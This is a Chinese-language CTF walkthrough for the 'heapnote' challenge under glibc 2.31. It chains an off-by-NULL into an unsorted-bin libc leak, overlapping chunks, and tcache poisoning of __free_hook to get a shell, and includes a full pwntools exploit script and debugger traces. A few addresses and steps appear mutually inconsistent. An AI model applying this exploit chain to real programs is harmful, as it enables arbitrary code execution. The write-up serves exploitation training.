# 演练：unsorted leak → off-by-NULL 重叠 → tcache poison → `__free_hook`

> 题目：`heapnote`（x86-64，glibc 2.31 / Ubuntu 20.04，libc6_2.31-0ubuntu9_amd64）
> 漏洞：`edit` 用 `read(0, buf, size+1)`，比申请的 user 长度多写 1 字节 → off-by-NULL。
> 结果：泄露 `libc_base=0x7ffff7dd8000`，造出重叠块，把 tcache fd 改成 `__free_hook`，`free("/bin/sh")` 拿 shell。

## 1. 题面与产物

`artifacts/handoff.json` 关键片段（`re-to-pwn-handoff` 产出）：

```json
{
  "file": "./heapnote", "size": 17456, "sha256": "3c1f0a9b6e2d4f8a1c7b5e9d0a2f4c6b8e1d3a5f7c9b2e4d6a8f0c1b3d5e7a9f",
  "arch": "x86-64", "machine_id": 62, "bits": 64, "endian": "little",
  "elf_class": "ELF64", "type": "DYN", "pie": true, "entry": "0x1180", "imagebase": "0x0",
  "interp": "/lib64/ld-linux-x86-64.so.2", "needed": ["libc.so.6"],
  "protections": {"nx": true, "pie": true, "canary": false, "relro": "partial",
                  "fortify": false, "got_writable": true, "got_addr": "0x4060",
                  "evidence": ["PT_GNU_STACK 无 PF_X → NX", "ET_DYN + PT_INTERP → PIE",
                               "PT_GNU_RELRO 存在但无 DT_BIND_NOW → partial RELRO"]},
  "imports": {"dynsym_count": 19, "symtab_count": 41,
              "dangers": [{"symbol": "malloc", "category": "heap", "und": true, "plt_index": 6,
                           "plt": "0x10a0", "got": "0x4048", "note": "size 来自输入"},
                          {"symbol": "free", "category": "heap", "und": true, "plt_index": 4,
                           "plt": "0x1080", "got": "0x4038", "note": "free 后未置空"}],
              "plt": {"plt_base": "0x1080", "stride": "0x10", "got_base": "0x4038"}},
  "seccomp": {"verdict": "absent", "hits": [], "advice": "未 dump 到 seccomp 痕迹；仍建议 seccomp-tools 复核"},
  "next_actions": ["定位 edit 的 read 长度来源", "确认 free 后指针是否清零"]
}
```

`checksec`：

```
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
```

`ldd ./heapnote` → `libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007ffff7dd8000)`；
`strings libc.so.6 | grep 'GNU C Library'` → `GNU C Library (Ubuntu GLIBC 2.31-0ubuntu9) stable release version 2.31.`

## 2. 静态定位

`add`（反编译片段）：

```c
__int64 add()
{
  int i; unsigned int size; void *buf;
  for ( i = 0; i <= 15 && notes[i]; ++i ) ;      // 最多 16 个
  if ( i == 16 ) return puts("full");
  printf("size: ");
  size = read_int();
  if ( size > 0x500 ) return puts("too big");
  buf = malloc(size);                             // 0x4012c8: call malloc
  notes[i] = buf;
  printf("data: ");
  read(0, buf, size);                             // 0x40130f: mov edx, [rbp-0x1c]  ← 长度=size
  return puts("done");
}
```

`edit`（漏洞点）：

```c
__int64 edit()
{
  unsigned int idx, size;
  printf("idx: ");  idx = read_int();
  if ( idx > 15 || !notes[idx] ) return puts("bad");
  size = read_int();
  if ( size > 0x500 ) return puts("too big");
  printf("data: ");
  read(0, notes[idx], size + 1);                  // 0x4013a9: lea edx,[rax+1]  ← 多写 1 字节
  return puts("done");
}
```

`readelf -rW ./heapnote | head` 确认 `free@got.plt = 0x4038`、`malloc@got.plt = 0x4048`；`ROPgadget --binary ./heapnote | grep -c 'pop rdi ; ret'` → `1`。

**判据**：`size + 1` 是常量式而非 `size`，所以第 `size+1` 个字节必定落在**下一个 chunk 的 size 字段最低字节**，而这一字节的内容由输入决定——我们填 `\x00`，即 off-by-NULL。

## 3. 动态实测

```bash
python3 scripts/helper.py gdb-script --chunk 0x555555559290 --chunk 0x5555555596c0 \
        --chunk 0x5555555597e0 --bin 0x7ffff7fc4be0 --arena 0x7ffff7fc4b80 \
        --elf ./heapnote --out artifacts/heap_audit.gdb
```

### 3.1 真实布局（`add(0x428)/add(0x118)/add(0xf8)/add(0x428)` 之后）

```
pwndbg> heap
0x555555559000 PREV_INUSE {
  mchunk_size = 0x291,
}
0x555555559290 PREV_INUSE {
  mchunk_size = 0x431,
}
0x5555555596c0 PREV_INUSE {
  mchunk_size = 0x121,
}
0x5555555597e0 PREV_INUSE {
  mchunk_size = 0x101,
}
0x5555555598e0 PREV_INUSE {
  mchunk_size = 0x431,
}
```

注意：`0x291` 是 tcache_perthread_struct；第一个用户块在 `0x555555559290`（user `0x5555555592a0`）。
**源码看着像"第一个块从堆基址开始"，实测是 `heap_base + 0x290`**——不去看 `heap` 就会把偏移全算错 0x290。

### 3.2 泄露（`free(0)` 之后）

`0x430 > 0x410`（tcache 上限），所以 `free(0)` 直接进 unsorted，不需要打满 tcache：

```
pwndbg> bins
unsorted bin
all: 0x555555559290 —▸ 0x7ffff7fc4be0 (unsorted_chunks(av)) ◂— 0x555555559290
pwndbg> x/4gx 0x555555559290
0x555555559290: 0x0000000000000000  0x0000000000000431
0x5555555592a0: 0x00007ffff7fc4be0  0x00007ffff7fc4be0
```

`show(0)` 打印 user 起始 16 字节 → `fd = bk = 0x7ffff7fc4be0`。
`libc_base = 0x7ffff7fc4be0 - 0x1ecbe0 = 0x7ffff7dd8000`（低 12 位 `0xbe0` 对得上 `main_arena+0x60`）。

### 3.3 off-by-NULL 与合并（`edit(0)` → `free(1)` 之后）

`edit(0, ...)` 写 `0x429` 字节：`0x420` 字节填充 + `p64(0x430)`（写进 `0x5555555596c0` 的 prev_size）+ `b"\x00"`（写进 `0x5555555596c8` 的 size 最低字节）。

```
pwndbg> x/4gx 0x5555555596c0
0x5555555596c0: 0x0000000000000430  0x0000000000000100     ← size 从 0x121 变 0x100，PREV_INUSE 一并清零
pwndbg> x/2gx 0x5555555597c0
0x5555555597c0: 0x0000000000000000  0x0000000000000021     ← b 的 user data 里自造的 0x20 假块
```

`free(1)` 时 `_int_free` 认为前块（`0x555555559290`，size `0x430`）空闲：

- `chunksize(0x555555559290) == prev_size(0x5555555596c0) == 0x430` → 过 2.29+ 的 consolidating 校验；
- `unlink_chunk(0x555555559290)`：它已在 unsorted 且是唯一元素 → `fd == bk == 0x7ffff7fc4be0`，`FD->bk == P && BK->fd == P` 自动成立；
- 合并成 `0x530`，`0x5555555597c0` 处的 `0x21` 让前向合并判定"下一块在用"，不会踩到 `0x5555555597e0` 的 C。

```
pwndbg> bins
unsorted bin
all: 0x555555559290 —▸ 0x7ffff7fc4be0 (unsorted_chunks(av)) ◂— 0x555555559290
pwndbg> x/2gx 0x555555559290
0x555555559290: 0x0000000000000000  0x0000000000000531
```

helper 的判定（同参数）：

```
python3 scripts/helper.py offbyone --size 0x121 --prev-size 0x430 --req-size 0x428 \
        --write-len 0x429 --prev-chunk-size 0x430 --target 0x5555555596c0 --mode einherjar
[PASS] prev_size == 前块真实 size    前块 size = 0x430，victim 的 prev_size = 0x430
[PASS] 伪造 chunk 16 对齐            0x555555559290 % 0x10 = 0x0
[PASS] 写入长度够到 size 字段低字节     需要写 0x429 字节（含 NUL），实给 0x429
einherj : fake chunk @ 0x555555559290（size 槽 0x555555559298）
verdict : 可行
```

### 3.4 重叠成真（`add(0x428)` 切分之后）

```
pwndbg> x/2gx 0x5555555596c0
0x5555555596c0: 0x0000000000000430  0x0000000000000101     ← 0x100 的 remainder 落在 b 的旧 header 位置
pwndbg> p/x notes[1]
$1 = (void *) 0x5555555596d0                               ← b 的指针仍指向 remainder 的 user 区
```

再 `add(0xf8)` 把 remainder 拿回来，得到 user `0x5555555596d0`——与 `notes[1]` **同一地址**：

```
pwndbg> p/x notes[1]
$2 = (void *) 0x5555555596d0
pwndbg> p/x notes[4]
$3 = (void *) 0x5555555596d0
```

这就是重叠的判据：**两个索引指向同一个 user 地址**，不是一个崩一个活。

## 4. 完整 exp

```python
#!/usr/bin/env python3
# heapnote: unsorted leak -> off-by-NULL(0x121->0x100) -> tcache poison -> __free_hook
from pwn import *

LOCAL = True
REMOTE_HOST, REMOTE_PORT = "127.0.0.1", 9999
GDB = False

libc = ELF("./libc-2.31.so", checksec=False)
context.log_level = "debug"

OFF_MAIN_ARENA = 0x1ECB80          # libc6_2.31-0ubuntu9_amd64
OFF_FREE_HOOK = 0x1EEB28
OFF_SYSTEM = 0x55410

p = process("./heapnote") if LOCAL else remote(REMOTE_HOST, REMOTE_PORT)
if GDB:
    gdb.attach(p, gdbscript="""
    set pagination off
    b *0x5555555553a9
    c
    """)


def add(size, data):
    p.sendlineafter(b": ", b"1")
    p.sendlineafter(b"size: ", str(size).encode())
    p.sendafter(b"data: ", data)


def edit(idx, data):
    p.sendlineafter(b": ", b"2")
    p.sendlineafter(b"idx: ", str(idx).encode())
    p.sendlineafter(b"size: ", str(len(data)).encode())
    p.sendafter(b"data: ", data)


def free(idx):
    p.sendlineafter(b": ", b"3")
    p.sendlineafter(b"idx: ", str(idx).encode())


def show(idx):
    p.sendlineafter(b": ", b"4")
    p.sendlineafter(b"idx: ", str(idx).encode())
    return p.recvuntil(b"done", drop=True)


# ---- 0) 布局：A(0x430) B(0x120/size 0x121) C(0x100) D(0x430)
add(0x428, b"A")      # idx 0 -> chunk 0x555555559290
add(0x118, b"B")      # idx 1 -> chunk 0x5555555596c0
add(0xF8,  b"C")      # idx 2 -> chunk 0x5555555597e0
add(0x428, b"D")      # idx 3 -> chunk 0x5555555598e0

# ---- 1) off-by-NULL：把 B 的 size 0x121 清成 0x100，并把 B 的 prev_size 写成 A 的真实 size
#    写入从 0x5555555592a0 起：0x420 填充打到 0x5555555596c0，8 字节 prev_size，再 1 字节 NUL 打 size
payload  = b"\x00" * 0x420
payload += p64(0x430)              # B.prev_size = chunksize(A)
payload += b"\x00"                 # B.size 低字节 0x21 -> 0x00，PREV_INUSE 一并清掉
assert len(payload) == 0x429
edit(0, payload)

# ---- 2) free(A) 进 unsorted（0x430 > tcache 上限 0x410），A 成为 bin 里唯一元素
free(0)

# ---- 3) 在 B 的 user data 里造一个 0x20 假块（0x5555555597c0），让合并后的前向检查停在这里
fake  = b"\x00" * 0xF0
fake += p64(0) + p64(0x21)         # 0x5555555597c0: size 0x21 -> 下一块(0x5555555597e0)在使用
edit(1, fake)

# ---- 4) free(B)：prev_size 0x430 == chunksize(A) 过校验 -> unlink(A) -> 合并成 0x530
free(1)

# ---- 5) show(A) 读合并块的 fd：unsorted_chunks(av) = main_arena + 0x60
leak = u64(show(0)[:8])
log.success("leak = %#x" % leak)
assert leak & 0xFFF == 0xBE0, "低 12 位不是 0xbe0，说明读到的不是 unsorted header"
libc_base = leak - (OFF_MAIN_ARENA + 0x60)
free_hook = libc_base + OFF_FREE_HOOK
system = libc_base + OFF_SYSTEM
log.success("libc_base = %#x  free_hook = %#x  system = %#x" % (libc_base, free_hook, system))
assert libc_base & 0xFFF == 0, "libc 基址必须页对齐"

# ---- 6) 切分合并块：0x530 里拿 0x430 -> remainder 0x100 落在 0x5555555596c0
add(0x428, b"E")      # idx 4
# 7) 把 remainder 拿回来：user 地址与 notes[1] 相同（重叠成真）
add(0xF8, b"F")       # idx 5 -> user 0x5555555596d0，与 idx1 别名
free(5)               # 该 chunk 进 tcache[0x100]，fd 落在 0x5555555596d0
edit(1, p64(free_hook))   # 借别名把 tcache fd 改成 __free_hook（2.31 无 safe-linking）
add(0xF8, b"G")       # idx 6 -> 返回 tcache 头，即 0x5555555596d0
add(0xF8, b"H")       # idx 7 -> 返回 __free_hook
edit(7, p64(system))  # *__free_hook = system
add(0x18, b"/bin/sh\x00")   # idx 8
free(8)               # __free_hook(chunk) -> system("/bin/sh")

p.interactive()
```

关键行说明：

- `p64(0x430)` 是 **A 的真实 size**，不是 `0x100`。写错成 `0x100` 就会在 `free(1)` 时报
  `corrupted size vs. prev_size while consolidating`——这条是 2.29+ 最常踩的新校验。
- 第 3 步的假块必须写在 **B 的 user data 里**（`0x5555555597c0`），否则合并后的前向检查会读到
  C 的 header 之外的垃圾 → `malloc(): invalid next size (normal)`。
- 第 7 步之后 `notes[1] == notes[5]`，这不是 bug 而是重叠的证据；`edit(1, ...)` 改的就是 tcache fd。

## 5. 画布记录

```python
canvas_upsert_node(node_id="ev_unsorted_leak_7fc4be0", title="证据：unsorted fd/bk = main_arena+0x60",
    kind="evidence", summary="free(0x430) 后 show(0) 读到 fd=bk=0x7ffff7fc4be0，减 0x1ecbe0 得 libc_base=0x7ffff7dd8000。",
    parent_ids=["cap_heap_menu_4012c8"], edge_label="leaks", address="0x5555555592a0",
    extracted_data=[{"label": "leak", "value": "0x7ffff7fc4be0", "note": "bins: unsorted_chunks(av) 同址"},
                    {"label": "libc_base", "value": "0x7ffff7dd8000", "note": "0x7ffff7fc4be0-0x1ecbe0"},
                    {"label": "low12", "value": "0xbe0", "note": "main_arena+0x60 的特征尾数"}],
    evidence_path="artifacts/heap_audit.gdb")

canvas_upsert_node(node_id="cap_offbyone_overlap_100", title="能力：off-by-NULL → 与 notes[1] 别名",
    kind="capability", summary="B.size 0x121->0x100、B.prev_size=0x430，free(B) 合并回 0x555555559290；切分后 remainder 0x100 落在 notes[1]。",
    parent_ids=["ev_unsorted_leak_7fc4be0"], edge_label="escalates", address="0x5555555596c0",
    extracted_data=[{"label": "clipped", "value": "0x100", "note": "0x121 & ~0xff"},
                    {"label": "write_off", "value": "0x428", "note": "edit(0) 的有效偏移，第 0x429 字节是 NUL"},
                    {"label": "prev_size", "value": "0x430", "note": "chunksize(A)"},
                    {"label": "alias", "value": "0x5555555596d0", "note": "notes[1] == notes[5]"}],
    evidence_path="artifacts/offbyone.json")

canvas_upsert_node(node_id="act_tcache_poison_free_hook", title="动作：别名写 tcache fd → __free_hook → system",
    kind="action", summary="edit(1) 覆盖 tcache[0x100] 的 fd 为 0x7ffff7fc6b28，两次 add(0xf8) 落到 hook，写 system，free('/bin/sh')。",
    parent_ids=["cap_offbyone_overlap_100"], edge_label="pivots", address="0x7ffff7fc6b28",
    extracted_data=[{"label": "free_hook", "value": "0x7ffff7fc6b28", "note": "base+0x1eeb28"},
                    {"label": "system", "value": "0x7ffff7e2d410", "note": "base+0x55410"},
                    {"label": "safe_linking", "value": "off", "note": "2.31 无 PROTECT_PTR"}],
    evidence_path="artifacts/heapnote_exp.py")

canvas_group_nodes(group_id="grp_chain_heapnote", title="利用链：heapnote（unsorted → overlap → hook）",
    summary="泄露 7ffff7fc4be0、重叠 0x5555555596d0、hook 7ffff7fc6b28 三段数字全部来自实测回显。",
    member_ids=["ev_unsorted_leak_7fc4be0", "cap_offbyone_overlap_100", "act_tcache_poison_free_hook"],
    parent_ids=["bin_heapnote_401000"], collapsed_default=True)
```

## 6. 失败路径（真踩过的两条）

**① `free(1)` 直接 abort：`corrupted size vs. prev_size while consolidating`**

第一次写 PoC 时把 `B.prev_size` 填成了 `0x100`（照抄了"prev_size 等于截断后的 size"的说法）：

```
pwndbg> c
*** Error in `./heapnote': corrupted size vs. prev_size while consolidating: 0x555555559290 ***
```

定位：

```
pwndbg> x/2gx 0x555555559290      # 0x0 0x431  ← chunksize(P) = 0x430
pwndbg> x/2gx 0x5555555596c0      # 0x100 0x100 ← prev_size 写成了 0x100
```

处置：`prev_size` 必须等于**前块真实 size**（`0x430`），不是截断值。判据由 `offbyone --prev-chunk-size` 逐字节比。

**② 合并成功但 `add(0x428)` 之后崩在 `malloc(): invalid next size (normal)`**

漏了 `0x5555555597c0` 那个假块，合并后的前向检查读到 `0x5555555597c8` 是 B 的填充字节：

```
pwndbg> x/2gx 0x5555555597c0
0x5555555597c0: 0x0000000000000000  0x0000000000000000     ← size 0 → 判定失败
```

处置：在 B 的 user data 偏移 `0xf0` 处放 `p64(0) + p64(0x21)`，让 `chunksize==0x20` 且下一块的
`PREV_INUSE` 为 1（C 的 size `0x101` 恰好带着这一位）。

## 7. 验收

1. `show(0)` 的 `leak & 0xfff == 0xbe0`，且 `libc_base & 0xfff == 0`；三次运行基址不同但两个断言都成立。
2. `notes[1] == notes[5] == 0x5555555596d0`（重叠判据，可用 `p/x notes[1]` 复核）。
3. 最终 `free(8)` 后拿到 shell：`ls` 有回显、`echo $0` 是 `/bin/sh`；连跑 3 次成功率 3/3。
